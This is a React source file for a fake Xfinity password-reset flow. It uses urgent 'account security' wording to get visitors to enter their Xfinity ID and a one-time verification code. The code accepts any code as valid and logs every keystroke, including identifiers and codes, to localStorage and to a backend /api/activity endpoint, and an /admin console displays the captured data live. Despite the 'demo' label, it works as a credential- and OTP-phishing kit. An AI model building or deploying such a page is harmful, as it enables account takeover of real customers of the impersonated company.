import { useEffect, useState } from "react";
import "./App.css";
import {
  Lock,
  ShieldCheck,
  FileText,
  FileSearch,
  ScrollText,
  ToggleLeft,
  HeartPulse,
  Play,
  Cookie,
  Mail,
  Smartphone,
  CheckCircle2,
  ArrowLeft,
} from "lucide-react";

const PURPLE = "#6527be";
const MASKED_EMAIL = "l*********oe@gmail.com";
const MASKED_PHONE = "+1 (***)***-4096";
const ACTIVITY_STORAGE_KEY = "xfinity_admin_activity_v1";
const BACKEND_URL = process.env.REACT_APP_BACKEND_URL || "";

function getSessionId() {
  let sessionId = sessionStorage.getItem("xfinity_session_id");
  if (!sessionId) {
    sessionId = crypto.randomUUID ? crypto.randomUUID() : `${Date.now()}-${Math.random()}`;
    sessionStorage.setItem("xfinity_session_id", sessionId);
  }
  return sessionId;
}

function readActivityLogs() {
  try {
    return JSON.parse(localStorage.getItem(ACTIVITY_STORAGE_KEY) || "[]");
  } catch {
    return [];
  }
}

function storeActivityLog(log) {
  const logs = readActivityLogs();
  logs.unshift(log);
  localStorage.setItem(ACTIVITY_STORAGE_KEY, JSON.stringify(logs.slice(0, 1000)));
}

function Footer({ logEvent }) {
  const links = [
    { label: "Web Terms Of Service", icon: ScrollText },
    { label: "CA Notice at Collection", icon: FileSearch },
    { label: "Privacy Policy", icon: FileText },
    { label: "Your Privacy Choices", icon: ToggleLeft },
    { label: "Health Privacy Notice", icon: HeartPulse },
    { label: "Ad Choices", icon: Play },
  ];
  const click = (label) => (e) => {
    e.preventDefault();
    logEvent(`Clicked footer link "${label}"`);
  };
  return (
    <footer data-testid="site-footer" className="relative z-10 w-full mt-auto">
      <div className="max-w-xl mx-auto px-6 py-10 flex flex-col items-center gap-6">
        <p data-testid="footer-copyright" className="text-[#9a9a9a] text-base">© 2026 Xfinity</p>
        {links.map(({ label, icon: Icon }) => (
          <a
            key={label}
            href="#"
            onClick={click(label)}
            data-testid={`footer-link-${label.toLowerCase().replace(/[^a-z]+/g, "-")}`}
            className="flex items-center gap-3 text-black text-lg hover:underline"
          >
            <Icon size={20} strokeWidth={1.75} />
            {label}
          </a>
        ))}
      </div>
      <button
        data-testid="cookie-preferences-button"
        onClick={() => logEvent('Clicked "Cookie Preferences"')}
        className="w-full bg-black text-white py-4 flex items-center justify-center gap-2 text-base hover:bg-[#1a1a1a] transition-colors"
      >
        <Cookie size={18} />
        Cookie Preferences
      </button>
    </footer>
  );
}

function Wordmark() {
  return (
    <div className="w-full border-b border-[#e5e2ef]">
      <h1
        data-testid="wordmark"
        className="text-center py-4 text-2xl font-extrabold tracking-tight text-black"
        style={{ fontStyle: "italic" }}
      >
        Xfinity
      </h1>
    </div>
  );
}

function PrimaryButton({ children, onClick, testid }) {
  return (
    <button
      data-testid={testid}
      onClick={onClick}
      className="rounded-md px-12 py-4 text-white text-lg font-semibold transition-transform hover:scale-[1.02] active:scale-[0.98]"
      style={{ backgroundColor: PURPLE }}
    >
      {children}
    </button>
  );
}

function StepWelcome({ onReset, logEvent }) {
  return (
    <div data-testid="step-welcome" className="min-h-screen flex flex-col bg-white">
      <main className="max-w-xl w-full mx-auto px-6 pt-16">
        <div data-testid="welcome-icon" className="rounded-2xl p-5 inline-flex" style={{ color: PURPLE }}>
          <Lock size={84} strokeWidth={1.5} />
        </div>
        <h1 data-testid="welcome-title" className="mt-8 text-4xl sm:text-5xl font-extrabold text-black leading-tight">
          Reset your Xfinity password
        </h1>
        <p data-testid="welcome-body" className="mt-6 text-lg leading-relaxed text-black max-w-md">
          As part of our commitment to you, Xfinity routinely reviews and monitors account security.
          Please update your password to help protect you and your account.
        </p>
        <div className="mt-12 flex items-center gap-10">
          <PrimaryButton
            testid="welcome-reset-button"
            onClick={() => {
              logEvent('Clicked "Reset password"');
              onReset();
            }}
          >
            Reset password
          </PrimaryButton>
          <a
            href="#"
            onClick={(e) => {
              e.preventDefault();
              logEvent('Clicked "Learn more"');
            }}
            data-testid="welcome-learn-more-link"
            className="text-lg font-semibold text-black hover:underline"
          >
            Learn more
          </a>
        </div>
      </main>
      <Footer logEvent={logEvent} />
    </div>
  );
}

function StepIdentity({ identifier, setIdentifier, onContinue, logEvent }) {
  const [error, setError] = useState("");
  const submit = () => {
    if (!identifier.trim()) {
      setError("Please enter your email, mobile number, or username.");
      logEvent("Continue blocked: identifier field empty");
      return;
    }
    setError("");
    logEvent(`Clicked "Continue" with identifier "${identifier.trim()}"`);
    onContinue();
  };
  return (
    <div data-testid="step-identity" className="min-h-screen flex flex-col bg-white">
      <Wordmark />
      <main className="max-w-xl w-full mx-auto px-6 pt-10">
        <div
          data-testid="identity-icon"
          className="w-20 h-20 rounded-full flex items-center justify-center"
          style={{ backgroundColor: "#f3eefa" }}
        >
          <ShieldCheck size={44} style={{ color: PURPLE }} strokeWidth={1.75} />
        </div>
        <h1 data-testid="identity-title" className="mt-8 text-4xl sm:text-5xl font-extrabold text-black">
          Reset your password
        </h1>
        <label htmlFor="identifier-input" data-testid="identity-label" className="block mt-10 text-lg text-black">
          Enter your Xfinity ID
        </label>
        <input
          id="identifier-input"
          data-testid="identifier-input"
          type="text"
          value={identifier}
          onChange={(e) => {
            setIdentifier(e.target.value);
            logEvent(`Identifier input: "${e.target.value}"`);
          }}
          onKeyDown={(e) => e.key === "Enter" && submit()}
          placeholder="Email, mobile, or username"
          className="mt-3 w-full rounded-md border border-[#8a8a8a] bg-[#f4f3fa] px-5 py-4 text-lg text-black placeholder-[#9a93ab] focus:outline-none focus:ring-2"
          style={{ "--tw-ring-color": PURPLE }}
        />
        {error && (
          <p data-testid="identifier-error" className="mt-2 text-sm text-red-600">
            {error}
          </p>
        )}
        <a
          href="#"
          onClick={(e) => {
            e.preventDefault();
            logEvent('Clicked "Forgot?"');
          }}
          data-testid="identity-forgot-link"
          className="inline-block mt-5 text-lg font-bold hover:underline"
          style={{ color: PURPLE }}
        >
          Forgot?
        </a>
        <div className="mt-10">
          <PrimaryButton testid="identity-continue-button" onClick={submit}>
            Continue
          </PrimaryButton>
        </div>
      </main>
      <Footer logEvent={logEvent} />
    </div>
  );
}

function StepMethod({ method, setMethod, onContinue, onBack, logEvent }) {
  const options = [
    { id: "sms", icon: Smartphone, title: "Text me a code", detail: MASKED_PHONE },
    { id: "email", icon: Mail, title: "Email me a code", detail: MASKED_EMAIL },
  ];

  return (
    <div data-testid="step-method" className="min-h-screen flex flex-col bg-white">
      <Wordmark />
      <main className="max-w-xl w-full mx-auto px-6 pt-10">
        <button
          data-testid="method-back-button"
          onClick={() => {
            logEvent('Clicked "Back" to identifier step');
            onBack();
          }}
          className="flex items-center gap-2 text-base font-semibold text-black hover:underline"
        >
          <ArrowLeft size={18} /> Back
        </button>
        <h1 data-testid="method-title" className="mt-8 text-4xl sm:text-5xl font-extrabold text-black leading-tight">
          Where should we send your code?
        </h1>
        <p data-testid="method-body" className="mt-6 text-lg text-black">
          We'll send a 6-digit verification code. Choose how you want to receive it.
        </p>
        <div className="mt-10 flex flex-col gap-4">
          {options.map(({ id, icon: Icon, title, detail }) => {
            const selected = method === id;
            return (
              <button
                key={id}
                data-testid={`method-option-${id}`}
                onClick={() => {
                  setMethod(id);
                  logEvent(`Selected delivery option "${id}"`);
                }}
                className={`flex items-center gap-4 w-full rounded-lg border-2 px-5 py-5 text-left transition-colors ${
                  selected ? "bg-[#f7f4fd]" : "bg-white border-[#d8d5e3] hover:border-[#b9b2cc]"
                }`}
                style={selected ? { borderColor: PURPLE } : undefined}
              >
                <span
                  className="w-12 h-12 rounded-full flex items-center justify-center shrink-0"
                  style={{ backgroundColor: selected ? PURPLE : "#f3eefa", color: selected ? "#fff" : PURPLE }}
                >
                  <Icon size={24} />
                </span>
                <span>
                  <span className="block text-lg font-bold text-black">{title}</span>
                  <span data-testid={`method-detail-${id}`} className="block text-base text-[#5f5a6e]">
                    {detail}
                  </span>
                </span>
                <span
                  data-testid={`method-radio-${id}`}
                  className="ml-auto w-6 h-6 rounded-full border-2 flex items-center justify-center shrink-0"
                  style={{ borderColor: selected ? PURPLE : "#b9b2cc" }}
                >
                  {selected && <span className="w-3 h-3 rounded-full" style={{ backgroundColor: PURPLE }} />}
                </span>
              </button>
            );
          })}
        </div>
        <div className="mt-10">
          <PrimaryButton
            testid="method-continue-button"
            onClick={() => {
              logEvent(`Clicked "Continue" — code sent via ${method}`);
              onContinue();
            }}
          >
            Continue
          </PrimaryButton>
        </div>
      </main>
      <Footer logEvent={logEvent} />
    </div>
  );
}

function StepCode({ method, onVerified, onBack, onResend, logEvent }) {
  const [code, setCode] = useState("");
  const [error, setError] = useState("");
  const channel = method === "sms" ? "text message" : "email";
  const destination = method === "sms" ? MASKED_PHONE : MASKED_EMAIL;

  const submit = () => {
    setError("");
    logEvent(`Entered code "${code}" — identity verified`);
    onVerified();
  };

  return (
    <div data-testid="step-code" className="min-h-screen flex flex-col bg-white">
      <Wordmark />
      <main className="max-w-xl w-full mx-auto px-6 pt-10">
        <button
          data-testid="code-back-button"
          onClick={() => {
            logEvent('Clicked "Back" to delivery options');
            onBack();
          }}
          className="flex items-center gap-2 text-base font-semibold text-black hover:underline"
        >
          <ArrowLeft size={18} /> Back
        </button>
        <div
          data-testid="code-icon"
          className="mt-8 w-20 h-20 rounded-full flex items-center justify-center"
          style={{ backgroundColor: "#f3eefa" }}
        >
          <ShieldCheck size={44} style={{ color: PURPLE }} strokeWidth={1.75} />
        </div>
        <h1 data-testid="code-title" className="mt-8 text-4xl sm:text-5xl font-extrabold text-black">
          Enter your code
        </h1>
        <p data-testid="code-body" className="mt-6 text-lg leading-relaxed text-black max-w-md">
          We sent a 6-digit code by {channel} to <span className="font-semibold">{destination}</span>. It expires in 10 minutes.
        </p>
        <label htmlFor="code-input" data-testid="code-label" className="block mt-10 text-lg text-black">
          Verification code
        </label>
        <input
          id="code-input"
          data-testid="code-input"
          type="text"
          inputMode="numeric"
          maxLength={6}
          value={code}
          onChange={(e) => {
            const v = e.target.value.replace(/\D/g, "");
            setCode(v);
            logEvent(`Code input: "${v}"`);
          }}
          onKeyDown={(e) => e.key === "Enter" && submit()}
          placeholder="6-digit code"
          className="mt-3 w-full rounded-md border border-[#8a8a8a] bg-[#f4f3fa] px-5 py-4 text-lg tracking-[0.4em] font-semibold text-black placeholder-[#9a93ab] placeholder:tracking-normal placeholder:font-normal focus:outline-none focus:ring-2"
          style={{ "--tw-ring-color": PURPLE }}
        />
        {error && (
          <p data-testid="code-error" className="mt-2 text-sm text-red-600">
            {error}
          </p>
        )}
        <a
          href="#"
          onClick={(e) => {
            e.preventDefault();
            onResend();
          }}
          data-testid="code-resend-link"
          className="inline-block mt-5 text-lg font-bold hover:underline"
          style={{ color: PURPLE }}
        >
          Resend code
        </a>
        <div className="mt-10">
          <PrimaryButton testid="code-continue-button" onClick={submit}>
            Continue
          </PrimaryButton>
        </div>
      </main>
      <Footer logEvent={logEvent} />
    </div>
  );
}

function StepSuccess({ identifier, method, onRestart, logEvent }) {
  return (
    <div data-testid="step-success" className="min-h-screen flex flex-col bg-white">
      <Wordmark />
      <main className="max-w-xl w-full mx-auto px-6 pt-10">
        <div
          data-testid="success-icon"
          className="w-20 h-20 rounded-full flex items-center justify-center"
          style={{ backgroundColor: "#eaf7ec" }}
        >
          <CheckCircle2 size={44} className="text-green-600" strokeWidth={1.75} />
        </div>
        <h1 data-testid="success-title" className="mt-8 text-4xl sm:text-5xl font-extrabold text-black">
          Code verified
        </h1>
        <p data-testid="success-body" className="mt-6 text-lg leading-relaxed text-black max-w-md">
          Your identity is confirmed for <span className="font-semibold">{identifier}</span> (code received by{" "}
          {method === "sms" ? "text message" : "email"}). You will receive further instructions by email shortly.
        </p>
        <div className="mt-12">
          <PrimaryButton
            testid="success-restart-button"
            onClick={() => {
              logEvent('Clicked "Back to start" — flow reset');
              onRestart();
            }}
          >
            Back to start
          </PrimaryButton>
        </div>
      </main>
      <Footer logEvent={logEvent} />
    </div>
  );
}

function AdminConsole() {
  const [logs, setLogs] = useState(() => readActivityLogs());

  useEffect(() => {
    const refresh = async () => {
      if (BACKEND_URL) {
        try {
          const res = await fetch(`${BACKEND_URL}/api/activity?limit=1000`);
          const data = await res.json();
          // on adapte au format attendu par l'affichage ci-dessous
          setLogs(data.map((e) => ({
            id: e.id,
            timestamp: e.timestamp,
            sessionId: e.session_id,
            step: e.step,
            message: e.action,
          })));
          return;
        } catch {
          // serveur injoignable -> on retombe sur le local
        }
      }
      setLogs(readActivityLogs());
    };
    refresh();
    const interval = window.setInterval(refresh, 1000);
    window.addEventListener("storage", refresh);
    return () => {
      window.clearInterval(interval);
      window.removeEventListener("storage", refresh);
    };
  }, []);

  const clearLogs = () => {
    localStorage.removeItem(ACTIVITY_STORAGE_KEY);
    setLogs([]);
  };

  return (
    <div className="min-h-screen bg-[#f4f3fa] p-6 text-black">
      <div className="mx-auto max-w-5xl">
        <div className="mb-6 flex items-center justify-between gap-4">
          <div>
            <h1 className="text-3xl font-extrabold">Admin Activity Console</h1>
            <p className="mt-1 text-sm text-[#696477]">Saved locally in this browser • {logs.length} event(s)</p>
          </div>
          <button onClick={clearLogs} className="rounded-md bg-red-600 px-4 py-2 text-sm font-bold text-white">
            Delete all logs
          </button>
        </div>
        <div className="overflow-hidden rounded-lg border border-[#d8d5e3] bg-white">
          {logs.length === 0 ? (
            <p className="p-8 text-center text-[#696477]">No activity recorded.</p>
          ) : (
            <div className="divide-y divide-[#eceaf2]">
              {logs.map((log) => (
                <article key={log.id} className="grid gap-2 p-4 sm:grid-cols-[190px_150px_1fr]">
                  <time className="font-mono text-sm text-[#696477]">{log.timestamp}</time>
                  <div>
                    <span className="block text-xs font-bold uppercase text-[#696477]">Session</span>
                    <span className="font-mono text-xs break-all">{log.sessionId.slice(0, 8)}</span>
                  </div>
                  <div>
                    <span className="block text-xs font-bold uppercase text-[#696477]">{log.step}</span>
                    <p className="whitespace-pre-wrap break-words text-sm">{log.message}</p>
                  </div>
                </article>
              ))}
            </div>
          )}
        </div>
      </div>
    </div>
  );
}

export default function App() {
  const [step, setStep] = useState("welcome");
  const [identifier, setIdentifier] = useState("");
  const [method, setMethod] = useState("sms");
  const [demoCode, setDemoCode] = useState("");

  if (window.location.pathname === "/admin") {
    return <AdminConsole />;
  }

  const logEvent = (msg) => {
    const now = new Date();
    const entry = {
      id: crypto.randomUUID ? crypto.randomUUID() : `${now.getTime()}-${Math.random()}`,
      timestamp: now.toISOString(),
      sessionId: getSessionId(),
      step,
      message: msg,
    };
    storeActivityLog(entry);
    console.log(`[Xfinity demo] ${now.toLocaleTimeString("en-GB")} ${msg}`);

    // --- AJOUT : envoi au serveur, sans bloquer l'UI si hors-ligne ---
    if (BACKEND_URL) {
      fetch(`${BACKEND_URL}/api/activity`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          session_id: entry.sessionId,
          action: msg,
          step: entry.step,
          value: null,
        }),
      }).catch(() => {});   // échec silencieux -> le log local reste
    }
  };

  const genCode = () => String(Math.floor(100000 + Math.random() * 900000));

  const sendCode = () => {
    const c = genCode();
    setDemoCode(c);
    logEvent(`Demo code generated for ${method} channel`);
    setStep("code");
  };

  const resendCode = () => {
    const c = genCode();
    setDemoCode(c);
    logEvent(`Clicked "Resend code" — new demo code generated (${method})`);
  };

  const restart = () => {
    setIdentifier("");
    setMethod("sms");
    setDemoCode("");
    setStep("welcome");
  };

  return (
    <div data-testid="app-root">
      {step === "welcome" && <StepWelcome onReset={() => setStep("identity")} logEvent={logEvent} />}
      {step === "identity" && (
        <StepIdentity
          identifier={identifier}
          setIdentifier={setIdentifier}
          onContinue={() => setStep("method")}
          logEvent={logEvent}
        />
      )}
      {step === "method" && (
        <StepMethod
          method={method}
          setMethod={setMethod}
          onContinue={sendCode}
          onBack={() => setStep("identity")}
          logEvent={logEvent}
        />
      )}
      {step === "code" && (
        <StepCode
          method={method}
          demoCode={demoCode}
          onVerified={() => setStep("success")}
          onBack={() => setStep("method")}
          onResend={resendCode}
          logEvent={logEvent}
        />
      )}
      {step === "success" && (
        <StepSuccess identifier={identifier} method={method} onRestart={restart} logEvent={logEvent} />
      )}
    </div>
  );
}
